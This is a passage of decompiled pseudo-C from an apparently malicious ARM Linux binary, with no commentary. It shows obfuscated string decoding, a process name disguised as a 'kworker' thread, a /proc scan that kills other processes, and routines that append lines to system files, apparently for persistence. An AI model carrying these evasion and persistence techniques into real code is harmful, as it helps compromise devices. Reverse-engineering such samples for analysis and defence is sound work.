        iVar3 = FUN_0004d998(iVar2,puVar9,iVar10);
        if (-1 < iVar3) {
          if (iVar3 == 0) {
            FUN_0004d814(iVar2);
            *puVar9 = 0;
            if (iVar7 < 0) goto LAB_00022268;
          }
          else {
            iVar7 = iVar7 + iVar3;
            if (iVar7 <= iVar1) {
              iVar10 = 0x3fff - iVar7;
              goto LAB_00022214;
            }
            FUN_0004d814(iVar2);
            *(undefined1 *)(iVar7 + iVar8) = 0;
          }
          iVar1 = FUN_0004b5cc(DAT_00022434 + 0x22330,param_2);
          if (iVar1 != 0) {
            return;
          }
          goto LAB_00022268;
        }
        piVar5 = (int *)FUN_00043ca4();
      } while (*piVar5 == 4);
      FUN_0004d814(iVar2);
    }
LAB_00022268:
    iVar1 = FUN_00043e78(param_1,DAT_00022430);
    if (-1 < iVar1) {
      if ((int)(uint)(local_98 == 0) <= iStack_94) {
        uVar11 = FUN_00043e78(param_1,0);
        iVar2 = (int)uVar11;
        if (-1 < iVar2) {
          FUN_0004d8f8(iVar2,(int)((ulonglong)uVar11 >> 0x20),0xffffffff,0xffffffff,2);
          if ((-1 < extraout_r1) && (iVar7 = FUN_0004d998(iVar2,&local_c9,1), iVar7 != 1)) {
            local_c9 = '\0';
          }
          FUN_0004d814(iVar2);
        }
        if (local_c9 != '\n') {
          iVar2 = DAT_0002243c + 0x223a4;
          do {
            iVar7 = FUN_0004db68(iVar1,iVar2,1);
            if (-1 < iVar7) {
              if (iVar7 != 0) goto LAB_000222ac;
              break;
            }
            piVar5 = (int *)FUN_00043ca4();
          } while (*piVar5 == 4);
LAB_000222fc:
          FUN_0004d814(iVar1);
          return;
        }
      }
LAB_000222ac:
      uVar4 = FUN_0004b000(param_2);
      if (uVar4 != 0) {
        uVar6 = 0;
        do {
          iVar2 = FUN_0004db68(iVar1,param_2 + uVar6,uVar4 - uVar6);
          if (iVar2 < 0) {
            piVar5 = (int *)FUN_00043ca4();
            if (*piVar5 != 4) goto LAB_000222fc;
          }
          else {
            uVar6 = uVar6 + iVar2;
            if (iVar2 == 0) goto LAB_000222fc;
          }
        } while (uVar6 < uVar4);
      }
      iVar2 = DAT_00022438 + 0x22368;
      do {
        iVar7 = FUN_0004db68(iVar1,iVar2,1);
        if (-1 < iVar7) goto LAB_000222fc;
        piVar5 = (int *)FUN_00043ca4();
      } while (*piVar5 == 4);
      FUN_0004d814(iVar1);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00022440 @ 00022440
// ---------------------------------------------------------

void FUN_00022440(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  undefined1 auStack_1170 [152];
  undefined1 auStack_10d8 [4292];
  
  iVar1 = FUN_0004986c(param_1,auStack_1170);
  if (iVar1 == 0) {
    iVar1 = FUN_0004986c(param_1,auStack_10d8);
    if (iVar1 == 0) {
      FUN_000221c0(param_1,param_2);
      return;
    }
  }
  else {
    FUN_00020a7c(param_1);
    uVar2 = FUN_0004a214(auStack_10d8,0x10c0,DAT_00022540 + 0x22480,param_2);
    if ((uVar2 - 1 <= DAT_00022544) &&
       (iVar1 = FUN_00043e78(param_1,DAT_0002254c,DAT_00022548), -1 < iVar1)) {
      uVar5 = 0;
      do {
        iVar3 = FUN_0004db68(iVar1,auStack_10d8 + uVar5,uVar2 - uVar5);
        if (iVar3 < 0) {
          piVar4 = (int *)FUN_00043ca4();
          if (*piVar4 != 4) break;
        }
        else {
          uVar5 = uVar5 + iVar3;
          if (iVar3 == 0) break;
        }
      } while (uVar5 < uVar2);
      FUN_0004d814(iVar1);
      return;
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00022550 @ 00022550
// ---------------------------------------------------------

void FUN_00022550(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  byte *pbVar5;
  char *pcVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  char *pcVar12;
  char *pcVar13;
  undefined4 uVar14;
  char *pcVar15;
  undefined1 *puVar16;
  undefined1 auStack_c0 [156];
  
  iVar1 = FUN_0004986c(param_1,auStack_c0);
  if ((iVar1 == 0) && (iVar2 = FUN_00043e78(param_1,0), iVar1 = DAT_00022850, -1 < iVar2)) {
    iVar11 = DAT_00022848 + 0x2259c;
    iVar8 = 0;
    iVar10 = DAT_0002284c;
LAB_00022598:
    do {
      puVar16 = (undefined1 *)(iVar8 + iVar11);
      iVar3 = FUN_0004d998(iVar2,puVar16,iVar10);
      if (-1 < iVar3) {
        if (iVar3 == 0) {
          FUN_0004d814(iVar2);
          *puVar16 = 0;
          if (iVar8 < 0) {
            return;
          }
        }
        else {
          iVar8 = iVar8 + iVar3;
          if (iVar8 <= iVar1) {
            iVar10 = 0x3fff - iVar8;
            goto LAB_00022598;
          }
          FUN_0004d814(iVar2);
          *(undefined1 *)(iVar8 + iVar11) = 0;
        }
        pcVar15 = (char *)(DAT_00022858 + 0x22614);
        iVar1 = FUN_0004b5cc(pcVar15,DAT_00022854 + 0x256d4);
        if (iVar1 != 0) {
          return;
        }
        if (*pcVar15 == '\0') goto LAB_0002282c;
        uVar14 = *(undefined4 *)(DAT_0002285c + 0x2266c);
        pcVar13 = (char *)0x0;
        goto LAB_00022640;
      }
      piVar4 = (int *)FUN_00043ca4();
    } while (*piVar4 == 4);
    FUN_0004d814(iVar2);
  }
  return;
LAB_00022640:
  iVar1 = FUN_0004adec(pcVar15,10);
  pcVar6 = pcVar15;
  pcVar12 = pcVar13;
  if (iVar1 != 0) {
    uVar7 = iVar1 - (int)pcVar15;
    if (uVar7 != 0) goto LAB_0002266c;
    goto LAB_000226ac;
  }
  uVar7 = FUN_0004b000(pcVar15);
  if (uVar7 != 0) {
LAB_0002266c:
    do {
      if (*pcVar6 != '\t' && *pcVar6 != ' ') {
        if (((5 < uVar7) && (iVar2 = FUN_0004b098(pcVar6,uVar14,6), iVar2 == 0)) &&
           (pcVar12 = pcVar15, uVar7 != 6)) {
          pbVar5 = (byte *)(pcVar6 + 5);
          goto LAB_00022800;
        }
        break;
      }
      uVar7 = uVar7 - 1;
      pcVar6 = pcVar6 + 1;
    } while (uVar7 != 0);
    goto LAB_000226a4;
  }
  goto LAB_000226bc;
  while (pcVar12 = pcVar15, pcVar6 + (uVar7 - (int)pbVar5) + -1 != (char *)0x0) {
LAB_00022800:
    pbVar5 = pbVar5 + 1;
    pcVar12 = pcVar13;
    if (*pbVar5 != 0x20 && (*pbVar5 & 0xfb) != 9) break;
  }
LAB_000226a4:
  pcVar13 = pcVar12;
  if (iVar1 == 0) goto LAB_000226bc;
LAB_000226ac:
  pcVar15 = (char *)(iVar1 + 1);
  pcVar13 = pcVar12;
  if (*(char *)(iVar1 + 1) == '\0') goto LAB_000226bc;
  goto LAB_00022640;
LAB_000226bc:
  iVar1 = DAT_00022864;
  if (pcVar13 != (char *)0x0) {
    iVar10 = DAT_00022860 + 0x25798;
    iVar2 = FUN_0004b000(iVar10);
    iVar11 = (int)pcVar13 - (iVar1 + 0x226e8);
    iVar8 = FUN_0004b000(pcVar13);
    if ((uint)(iVar11 + 2 + iVar2 + iVar8) < 0x4000) {
      iVar3 = DAT_00022868 + 0x2271c;
      FUN_0004a5cc(iVar3,iVar1 + 0x226e8,iVar11);
      uVar7 = 0;
      *(undefined1 *)(iVar3 + iVar11) = 0;
      FUN_0004adc0(iVar3,iVar10);
      iVar1 = FUN_0004b000(iVar3);
      *(undefined1 *)(iVar3 + iVar1) = 10;
      FUN_0004a5cc(iVar3 + iVar1 + 1,pcVar13,iVar8 + 1);
      iVar2 = FUN_00043e78(param_1,DAT_00022870,DAT_0002286c);
      uVar9 = iVar8 + iVar1 + 1;
      if (iVar2 < 0) {
        return;
      }
      do {
        iVar1 = FUN_0004db68(iVar2,iVar3 + uVar7,uVar9 - uVar7);
        if (iVar1 < 0) {
          piVar4 = (int *)FUN_00043ca4();
          if (*piVar4 != 4) break;
        }
        else {
          uVar7 = uVar7 + iVar1;
          if (iVar1 == 0) break;
        }
      } while (uVar7 < uVar9);
      FUN_0004d814(iVar2);
      return;
    }
  }
LAB_0002282c:
  FUN_000221c0(param_1,DAT_00022874 + 0x25900);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00022878 @ 00022878
// ---------------------------------------------------------

void FUN_00022878(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  int iVar11;
  undefined4 *puVar12;
  int iVar13;
  int iVar14;
  undefined1 *puVar15;
  undefined1 auStack_63e8 [16];
  uint local_63d8;
  int local_6350;
  int local_634c;
  int local_6348;
  undefined2 local_6344;
  undefined1 auStack_5350 [4096];
  undefined1 auStack_4350 [4256];
  undefined1 auStack_32b0 [4288];
  undefined1 auStack_21f0 [4288];
  undefined1 auStack_1130 [16];
  uint local_1120;
  undefined4 *puVar10;
  
  iVar1 = DAT_000230ac;
  FUN_0004a214(auStack_4350,DAT_000230b4,*(undefined4 *)(DAT_000230b0 + 0x228b4),
               DAT_000230ac + 0x248dc);
  uVar8 = *(undefined4 *)(iVar1 + 0x26a1c);
  iVar1 = FUN_0004986c(uVar8,auStack_1130);
  if (iVar1 == 0) {
    FUN_000221c0(uVar8,auStack_4350);
  }
  puVar12 = (undefined4 *)(DAT_000230b8 + 0x26a94);
  puVar9 = (undefined4 *)(DAT_000230b8 + 0x26a7c);
  do {
    puVar10 = puVar9 + 1;
    FUN_00022550(*puVar9);
    iVar1 = DAT_000230bc;
    puVar9 = puVar10;
  } while (puVar12 != puVar10);
  FUN_00021a28(*(undefined4 *)(DAT_000230bc + 0x26abc));
  FUN_00021a28(*(undefined4 *)(iVar1 + 0x26ac0));
  uVar8 = *(undefined4 *)(iVar1 + 0x26ac4);
  iVar1 = FUN_0004986c(uVar8,auStack_1130);
  if ((((iVar1 == 0) && ((local_1120 & 0xf000) == 0x8000)) && ((local_1120 & 0x49) != 0)) &&
     (iVar2 = FUN_00043e78(uVar8,0), iVar1 = DAT_00023100, -1 < iVar2)) {
    iVar13 = DAT_00023108 + 0x22bf8;
    iVar6 = 0;
    iVar7 = DAT_00023104;
LAB_00022bf4:
    do {
      puVar15 = (undefined1 *)(iVar6 + iVar13);
      iVar3 = FUN_0004d998(iVar2,puVar15,iVar7);
      if (-1 < iVar3) {
        if (iVar3 == 0) {
          FUN_0004d814(iVar2);
          *puVar15 = 0;
          if (iVar6 < 1) goto LAB_0002295c;
        }
        else {
          iVar6 = iVar6 + iVar3;
          if (iVar6 <= iVar1) {
            iVar7 = 0x3fff - iVar6;
            goto LAB_00022bf4;
          }
          FUN_0004d814(iVar2);
          *(undefined1 *)(iVar6 + iVar13) = 0;
        }
        iVar1 = FUN_0004b5cc(DAT_00023158 + 0x22f74,DAT_00023154 + 0x26030);
        if (iVar1 == 0) goto LAB_0002295c;
        goto LAB_00022970;
      }
      piVar5 = (int *)FUN_00043ca4();
    } while (*piVar5 == 4);
    FUN_0004d814(iVar2);
  }
LAB_0002295c:
  FUN_000217b4(*(undefined4 *)(DAT_000230c0 + 0x26b10));
LAB_00022970:
  iVar1 = DAT_000230c4;
  FUN_00022550(*(undefined4 *)(DAT_000230c4 + 0x26b28));
  uVar8 = *(undefined4 *)(iVar1 + 0x26b2c);
  iVar1 = FUN_0004986c(uVar8,auStack_1130);
  if (iVar1 == 0) {
    FUN_00022550(uVar8);
  }
  else {
    FUN_000217b4();
  }
  iVar1 = DAT_000230c8;
  iVar2 = FUN_0004a214(auStack_1130,0x1080,*(undefined4 *)(DAT_000230cc + 0x229ec),
                       DAT_000230c8 + 0x229b8,DAT_000230c8 + 0x249b8);
  if (iVar2 - 1U <= DAT_000230d0) {
    FUN_00022440(*(undefined4 *)(iVar1 + 0x26b68),auStack_1130);
    FUN_00022440(*(undefined4 *)(iVar1 + 0x26b6c),auStack_1130);
  }
  iVar1 = DAT_000230d4;
  iVar6 = DAT_000230d4 + 0x229f8;
  iVar2 = FUN_0004a214(auStack_1130,0x10c0,*(undefined4 *)(DAT_000230d8 + 0x22a2c),iVar6,iVar6,
                       DAT_000230d4 + 0x249f8);
  if (iVar2 - 1U <= DAT_000230dc) {
    uVar8 = *(undefined4 *)(iVar1 + 0x26bb0);
    iVar1 = FUN_0004986c(uVar8,auStack_21f0);
    if (iVar1 == 0) {
      FUN_000221c0(uVar8,auStack_1130);
    }
    uVar8 = *(undefined4 *)(DAT_0002314c + 0x27018);
    iVar1 = FUN_0004986c(uVar8,auStack_21f0);
    if (iVar1 == 0) {
      FUN_000221c0(uVar8,auStack_1130);
    }
  }
  iVar1 = DAT_000230e0;
  FUN_00021a28(*(undefined4 *)(DAT_000230e0 + 0x26bfc));
  FUN_00021a28(*(undefined4 *)(iVar1 + 0x26c00));
  FUN_00021a28(*(undefined4 *)(iVar1 + 0x26c04));
  FUN_00022550(*(undefined4 *)(iVar1 + 0x26c08));
  FUN_00022550(*(undefined4 *)(iVar1 + 0x26c0c));
  local_6350 = DAT_000230e4;
  local_634c = DAT_000230e4 + -0x3510f300;
  local_6348 = DAT_000230e4 + -0x210f5c3;
  local_6344 = 0x6c;
  iVar1 = FUN_0004986c(&local_6350,auStack_1130);
  if (iVar1 == 0) {
    FUN_00022550(&local_6350);
  }
  else {
    FUN_000217b4();
  }
  iVar1 = FUN_0004986c(&local_6350,auStack_63e8);
  if ((iVar1 == 0) && ((local_63d8 & 0x49) != 0x49)) {
    FUN_000493bc(&local_6350,DAT_000230e8);
  }
  if (((*(int *)(DAT_000230ec + 0x22af0) == 0) &&
      (FUN_00021f68(), iVar1 = DAT_00023100, *(int *)(DAT_000230f0 + 0x22b04) != 0)) &&
     ((*(int *)(DAT_000230f4 + 0x22b18) != 0 && (*(char *)(DAT_000230f4 + 0x22b1c) != '\0')))) {
    iVar7 = DAT_000230f8 + 0x25c00;
    iVar13 = DAT_000230fc + 0x22b58;
    iVar2 = 0;
    do {
      do {
        iVar3 = iVar2;
        iVar2 = iVar3 + 1;
      } while (iVar3 == 1);
      FUN_00020ce8(iVar3,auStack_5350);
      iVar3 = FUN_00043e78(auStack_5350,0);
      if (-1 < iVar3) {
        iVar11 = 0;
        iVar14 = DAT_00023104;
LAB_00022b8c:
        do {
          puVar15 = (undefined1 *)(iVar11 + iVar13);
          iVar4 = FUN_0004d998(iVar3,puVar15,iVar14);
          if (-1 < iVar4) {
            if (iVar4 == 0) {
              FUN_0004d814(iVar3);
              *puVar15 = 0;
              if (iVar11 < 1) goto LAB_00022ec4;
            }
            else {
              iVar11 = iVar11 + iVar4;
              if (iVar11 <= iVar1) {
                iVar14 = 0x3fff - iVar11;
                goto LAB_00022b8c;
              }
              FUN_0004d814(iVar3);
              *(undefined1 *)(iVar11 + iVar13) = 0;
            }
            iVar3 = FUN_0004b5cc(DAT_00023150 + 0x22f20,iVar7);
            if (iVar3 == 0) goto LAB_00022ec4;
            goto LAB_00022ecc;
          }
          piVar5 = (int *)FUN_00043ca4();
        } while (*piVar5 == 4);
        FUN_0004d814(iVar3);
      }
LAB_00022ec4:
      FUN_000217b4(auStack_5350);
LAB_00022ecc:
      iVar3 = DAT_0002310c;
    } while (iVar2 != 0xc);
    iVar2 = FUN_0004a214(auStack_1130,0x1100,*(undefined4 *)(DAT_00023110 + 0x22c44),
                         DAT_0002310c + 0x24c84);
    iVar1 = DAT_00023174;
    if (iVar2 - 1U <= DAT_00023114) {
      iVar6 = iVar3 + 0x24c44;
      FUN_0004a214(auStack_5350,0x1000,DAT_00023178 + 0x23084,
                   *(undefined4 *)(DAT_00023174 + 0x2307c),iVar6);
      FUN_00022440(auStack_5350,auStack_1130);
      FUN_00022440(*(undefined4 *)((int)&DAT_000230b4 + iVar1),auStack_1130);
    }
    iVar1 = DAT_00023118;
    iVar2 = FUN_0004a214(auStack_1130,0x1100,*(undefined4 *)(DAT_0002311c + 0x22c84),
                         DAT_00023118 + 0x24cc0,iVar6);
    if (iVar2 - 1U <= DAT_00023114) {
      iVar6 = iVar1 + 0x24c80;
      FUN_0004a214(auStack_5350,0x1000,DAT_00023170 + 0x23048,
                   *(undefined4 *)(DAT_0002316c + 0x23070),iVar6);
      FUN_00022440(auStack_5350,auStack_1130);
    }
    iVar1 = FUN_0004a214(auStack_1130,0x1100,*(undefined4 *)(DAT_00023124 + 0x22cc0),
                         DAT_00023120 + 0x24cf8,iVar6);
    if (iVar1 - 1U <= DAT_00023114) {
      FUN_00022440(*(undefined4 *)(DAT_00023168 + 0x23058),auStack_1130);
    }
    iVar1 = DAT_00023128;
    iVar2 = FUN_0004a214(auStack_1130,0x1100,*(undefined4 *)(DAT_0002312c + 0x22cfc),
                         DAT_00023128 + 0x24d30);
    if (iVar2 - 1U <= DAT_00023114) {
      FUN_0004a214(auStack_5350,0x1000,DAT_00023164 + 0x22ff4,
                   *(undefined4 *)(DAT_00023160 + 0x23020),iVar1 + 0x24cf0);
      FUN_00022440(auStack_5350,auStack_1130);
    }
    iVar2 = FUN_0004a214(auStack_32b0,0x10c0,*(undefined4 *)(DAT_00023134 + 0x22d6c),
                         DAT_00023130 + 0x22d28,DAT_00023130 + 0x22d28,DAT_00023130 + 0x24d28);
    iVar1 = DAT_0002315c;
    if (iVar2 - 1U <= DAT_000230dc) {
      FUN_00022440(*(undefined4 *)(DAT_0002315c + 0x23000),auStack_32b0);
      FUN_00022440(*(undefined4 *)(iVar1 + 0x23004),auStack_32b0);
    }
    iVar1 = DAT_00023138;
    FUN_00022550(*(undefined4 *)(DAT_00023138 + 0x22db8));
    FUN_00022550(*(undefined4 *)(iVar1 + 0x22dbc));
    uVar8 = *(undefined4 *)(iVar1 + 0x22dc0);
    iVar1 = FUN_0004986c(uVar8,auStack_21f0);
    if (iVar1 == 0) {
      FUN_00022550(uVar8);
    }
    else {
      FUN_000217b4();
    }
    uVar8 = *(undefined4 *)(DAT_0002313c + 0x22e04);
    iVar1 = FUN_0004986c(uVar8,auStack_21f0);
    if (iVar1 == 0) {
      FUN_00022550(uVar8);
    }
    else {
      FUN_000217b4();
    }
    FUN_0004a214(auStack_21f0,0x10c0,DAT_00023144 + 0x22dec,DAT_00023140 + 0x22ddc,
                 DAT_00023140 + 0x24ddc);
    FUN_00022440(DAT_00023148 + 0x22e04,auStack_21f0);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0002317c @ 0002317c
// ---------------------------------------------------------

void FUN_0002317c(void)

{
  byte *pbVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  uint uVar8;
  undefined4 *puVar9;
  char *pcVar10;
  uint uVar11;
  char *pcVar12;
  int local_2108;
  int local_2104;
  int local_2100;
  undefined2 local_20fc;
  undefined1 local_20fa;
  char cStack_20f9;
  char local_20f8 [17];
  undefined1 local_20e7;
  char cStack_20e5;
  char local_20e4 [35];
  undefined1 local_20c1;
  undefined1 auStack_20c0 [16];
  uint local_20b0;
  int local_2090;
  int local_208c;
  undefined1 auStack_2028 [4096];
  undefined1 auStack_1028 [4100];
  
  pbVar1 = (byte *)(DAT_00023548 + 0x23193);
  pcVar12 = &cStack_20e5;
  uVar6 = DAT_0002354c;
  do {
    uVar8 = DAT_00023550 * (uVar6 + DAT_00023554 + (uVar6 + DAT_00023554 >> 0xd));
    pbVar1 = pbVar1 + 1;
    uVar8 = uVar8 + (uVar8 >> 0x11) & 7;
    uVar11 = DAT_00023550 * (uVar6 + (uVar6 >> 0xd));
    uVar6 = uVar6 + DAT_00023558;
    pcVar12 = pcVar12 + 1;
    *pcVar12 = (*pbVar1 << (8 - uVar8 & 0xff) | *pbVar1 >> uVar8) -
               ((char)uVar11 + (char)(uVar11 >> 0x11));
  } while (uVar6 != DAT_0002355c);
  pbVar1 = (byte *)(DAT_00023560 + 0x23207);
  pcVar12 = &cStack_20f9;
  local_20c1 = 0;
  uVar6 = DAT_00023564;
  do {
    uVar8 = DAT_00023550 * (uVar6 + DAT_00023554 + (uVar6 + DAT_00023554 >> 0xd));
    pbVar1 = pbVar1 + 1;
    uVar8 = uVar8 + (uVar8 >> 0x11) & 7;
    uVar11 = DAT_00023550 * (uVar6 + (uVar6 >> 0xd));
    uVar6 = uVar6 + DAT_00023558;
    pcVar12 = pcVar12 + 1;
    *pcVar12 = (*pbVar1 << (8 - uVar8 & 0xff) | *pbVar1 >> uVar8) -
               ((char)uVar11 + (char)(uVar11 >> 0x11));
  } while (uVar6 != DAT_00023568);
  local_20e7 = 0;
  iVar2 = FUN_0004b000(local_20e4);
  iVar3 = FUN_0004b000(local_20f8);
  pcVar12 = local_20f8 + iVar3 + 1;
  iVar3 = FUN_0004b000(pcVar12);
  iVar4 = FUN_0004986c(local_20e4,auStack_20c0);
  if ((iVar4 == 0) && ((local_20b0 & 0xf000) == 0x8000)) {
    pcVar10 = local_20e4 + iVar2 + 1;
    iVar2 = FUN_0004986c(pcVar10,auStack_20c0);
    if ((iVar2 == 0) && ((local_20b0 & 0xf000) == 0x8000)) {
      FUN_00044034(0,local_20f8,0,0x20,0);
      FUN_00044034(0,pcVar12,0,DAT_0002356c,0);
      FUN_00044034(0,pcVar12 + iVar3 + 1,0,0x20,0);
      iVar2 = FUN_000208cc(local_20f8);
      if (iVar2 != 0) {
        local_2108 = DAT_00023574;
        local_2104 = DAT_00023574 + -0x9ff40cc;
        local_2100 = DAT_00023574 + -0xa4309c3;
        local_20fa = 0;
        local_20fc = (undefined2)DAT_00023578;
        iVar2 = FUN_0004d9cc(&local_2108,auStack_2028,DAT_0002357c);
        if (0 < iVar2) {
          uVar7 = *(undefined4 *)(DAT_00023584 + 0x23434);
          iVar4 = DAT_00023588 + 0x25440;
          auStack_2028[iVar2] = 0;
          iVar2 = FUN_0004a214(auStack_1028,0x1000,uVar7,local_20f8,iVar4);
          if ((((iVar2 - 1U <= DAT_0002358c) &&
               (iVar2 = FUN_000213ac(auStack_2028,auStack_1028), iVar2 == 0)) &&
              (iVar5 = FUN_0004986c(auStack_1028,auStack_20c0), iVar2 = DAT_00023590, iVar5 == 0))
             && ((((local_20b0 & 0xf000) == 0x8000 && ((local_20b0 & 0x49) != 0)) &&
                 ((int)(uint)(local_2090 == 0) <= local_208c)))) {
            puVar9 = (undefined4 *)(DAT_00023590 + 0x234cc);
            iVar5 = DAT_00023590 + 0x234d0;
            FUN_0004a214(iVar5,0x1000,DAT_00023594 + 0x234d8,auStack_1028,iVar4);
            iVar4 = DAT_00023598;
            FUN_0004a214(iVar2 + 0x25510,0x1080,*(undefined4 *)(DAT_00023598 + 0x23504),iVar5,
                         iVar2 + 0x254d0);
            FUN_0004a214(iVar2 + 0x26590,0x10c0,*(undefined4 *)(iVar4 + 0x2350c),iVar2 + 0x25510);
            *puVar9 = 1;
          }
        }
        if (*(char *)(DAT_00023580 + 0x23410) != '\0') {
          FUN_000221c0(pcVar10,DAT_00023580 + 0x264d0);
        }
        FUN_0004daf0();
      }
      FUN_00044034(0,local_20f8,0,0x21,0);
      FUN_00044034(0,pcVar12,0,DAT_00023570,0);
      FUN_00044034(0,pcVar12 + iVar3 + 1,0,0x21,0);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0002359c @ 0002359c
// ---------------------------------------------------------

undefined4 FUN_0002359c(void)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  char *pcVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int *piVar12;
  byte *pbVar13;
  
  uVar5 = DAT_0002373c;
  iVar4 = DAT_00023738;
  iVar3 = DAT_00023734;
  iVar2 = DAT_00023730;
  uVar1 = DAT_0002372c;
  iVar11 = 0;
  piVar12 = (int *)(DAT_00023728 + 0x235c4);
  do {
    do {
      FUN_0004dac0(0x3c);
      if (*piVar12 != 0) {
        return 0;
      }
    } while ((((*(int *)(DAT_00023740 + 0x235e0) == 0) ||
              (*(char *)(DAT_00023740 + 0x235e4) == '\0')) ||
             (iVar11 = iVar11 + 1,
             uVar1 < ((uint)(iVar11 * -0x33333333) >> 1 | iVar11 * -0x80000000))) ||
            ((*piVar12 != 0 || (*(int *)(DAT_00023744 + 0x2362c) == 0))));
    pbVar13 = (byte *)(DAT_00023748 + 0x23643);
    pcVar6 = (char *)(DAT_0002374c + 0x23647);
    uVar8 = DAT_00023750;
    do {
      uVar9 = iVar2 * (uVar8 + iVar3 + (uVar8 + iVar3 >> 0xd));
      pbVar13 = pbVar13 + 1;
      uVar10 = uVar9 + (uVar9 >> 0x11) & 7;
      uVar9 = iVar2 * (uVar8 + (uVar8 >> 0xd));
      uVar8 = uVar8 + iVar4;
      pcVar6 = pcVar6 + 1;
      *pcVar6 = (*pbVar13 << (8 - uVar10 & 0xff) | *pbVar13 >> uVar10) -
                ((char)uVar9 + (char)(uVar9 >> 0x11));
    } while (uVar8 != uVar5);
    pcVar6 = (char *)(DAT_00023754 + 0x236a8);
    *(undefined1 *)(DAT_00023754 + 0x237e6) = 0;
    if (*pcVar6 == '\0') {
LAB_000236fc:
      if (*(char *)(DAT_00023760 + 0x2370c) != '\0') {
        FUN_00022878();
      }
    }
    else {
      do {
        FUN_0004db00(pcVar6);
        iVar7 = FUN_0004b000(pcVar6);
        pcVar6 = pcVar6 + iVar7 + 1;
      } while (*pcVar6 != '\0');
      if ((*(int *)(DAT_00023758 + 0x236e0) != 0) && (*(int *)(DAT_0002375c + 0x236f4) != 0))
      goto LAB_000236fc;
    }
    FUN_0002317c();
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00023764 @ 00023764
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00023764(void)

{
  byte bVar1;
  byte bVar2;
  char *pcVar3;
  byte *pbVar4;
  int iVar5;
  int iVar6;
  int *extraout_r1;
  uint uVar7;
  int *piVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  bool bVar13;
  undefined8 uVar14;
  undefined4 local_205c;
  char local_2058 [17];
  undefined1 local_2047;
  char cStack_2045;
  char local_2044 [35];
  undefined1 local_2021;
  int local_2020;
  undefined4 uStack_201c;
  int iStack_2018;
  undefined2 local_2014;
  undefined1 local_2012;
  int aiStack_1020 [1024];
  
  iVar6 = *(int *)(DAT_00024030 + 0x23774);
  *(undefined4 *)(DAT_00024034 + 0x23784) = 1;
  if (iVar6 != 0) {
    local_2044[0] = s__pro_kworker_u4_9__000240e4[0];
    local_2044[1] = s__pro_kworker_u4_9__000240e4[1];
    local_2044[2] = s__pro_kworker_u4_9__000240e4[2];
    local_2044[3] = s__pro_kworker_u4_9__000240e4[3];
    local_2020._0_1_ = s__pro_kworker_u4_9__000240e4[4];
    local_2020._1_1_ = s__pro_kworker_u4_9__000240e4[5];
    local_2020._2_1_ = s__pro_kworker_u4_9__000240e4[6];
    local_2020._3_1_ = s__pro_kworker_u4_9__000240e4[7];
    uStack_201c._0_1_ = s__pro_kworker_u4_9__000240e4[8];
    uStack_201c._1_1_ = s__pro_kworker_u4_9__000240e4[9];
    uStack_201c._2_1_ = s__pro_kworker_u4_9__000240e4[10];
    uStack_201c._3_1_ = s__pro_kworker_u4_9__000240e4[0xb];
    iStack_2018._0_1_ = s__pro_kworker_u4_9__000240e4[0xc];
    iStack_2018._1_1_ = s__pro_kworker_u4_9__000240e4[0xd];
    iStack_2018._2_1_ = s__pro_kworker_u4_9__000240e4[0xe];
    iStack_2018._3_1_ = s__pro_kworker_u4_9__000240e4[0xf];
    local_2044[4] = 'c';
    local_2044[5] = '\0';
    local_2014 = (undefined2)ram0x000240f4;
    local_2012 = 0;
    iVar6 = FUN_00043918(local_2044);
    if (iVar6 != 0) {
      uVar14 = FUN_0004d8b4();
      iVar10 = (int)uVar14;
      piVar8 = (int *)((ulonglong)uVar14 >> 0x20);
      while( true ) {
        uVar14 = FUN_00043960(iVar6,piVar8);
        iVar11 = (int)uVar14;
        if (iVar11 == 0) break;
        piVar8 = (int *)((ulonglong)uVar14 >> 0x20);
        if (*(byte *)(iVar11 + 0x13) - 0x30 < 10) {
          iVar5 = FUN_0004a484(iVar11 + 0x13);
          bVar13 = SBORROW4(iVar10,iVar5);
          iVar11 = iVar10 - iVar5;
          if (iVar10 != iVar5) {
            bVar13 = SBORROW4(iVar5,1);
            iVar11 = iVar5 + -1;
          }
          piVar8 = aiStack_1020;
          if (((iVar10 != iVar5 && iVar5 != 1) && iVar11 < 0 == bVar13) &&
             (iVar11 = FUN_00020c1c(), piVar8 = &local_2020, iVar11 == 0)) {
            iVar11 = FUN_0004aee4(aiStack_1020);
            piVar8 = (int *)0x12;
            if (iVar11 == 0) {
              FUN_00049304(iVar5);
              FUN_00049304(iVar5,9);
              piVar8 = extraout_r1;
            }
          }
        }
      }
      FUN_000438f4(iVar6);
    }
  }
  piVar8 = (int *)(DAT_00024038 + 0x237a0);
  if (-1 < *piVar8) {
    FUN_0004db68(*piVar8,DAT_0002403c + 0x237b8,1);
    FUN_0004d814(*piVar8);
    *piVar8 = -1;
  }
  iVar6 = DAT_00024044;
  if (*(int *)(DAT_00024040 + 0x237d4) == 0) {
    return;
  }
  if (*(int *)(DAT_00024044 + 0x2796c) != 0) {
    local_205c = DAT_00024044 + 0x268ac;
    FUN_00021b8c(*(undefined4 *)(DAT_00024044 + 0x27988));
    FUN_00021b8c(*(undefined4 *)(iVar6 + 0x2798c),local_205c);
    FUN_00021b8c(*(undefined4 *)(iVar6 + 0x27990),local_205c);
    FUN_00021b8c(*(undefined4 *)(iVar6 + 0x279ac),local_205c);
    FUN_00021b8c(*(undefined4 *)(iVar6 + 0x279b0),local_205c);
